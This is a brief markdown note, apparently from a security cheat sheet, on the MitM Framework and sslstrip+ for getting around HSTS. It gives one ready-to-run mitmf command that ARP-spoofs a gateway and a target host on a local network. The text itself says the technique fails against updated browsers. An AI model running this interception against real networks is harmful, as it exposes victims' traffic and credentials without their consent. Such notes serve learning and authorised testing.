# MitM Framework

We're on the forefront of the cyber-security arms-race.

sslstrip+ (sslstrip2) attempts to overcome HSTS. It is ineffective against updated browsers and systems.

```bash
mitmf -i eth0 --gateway 192.168.0.1 --arp --spoof --target 192.168.0.4 -k –-hsts
```
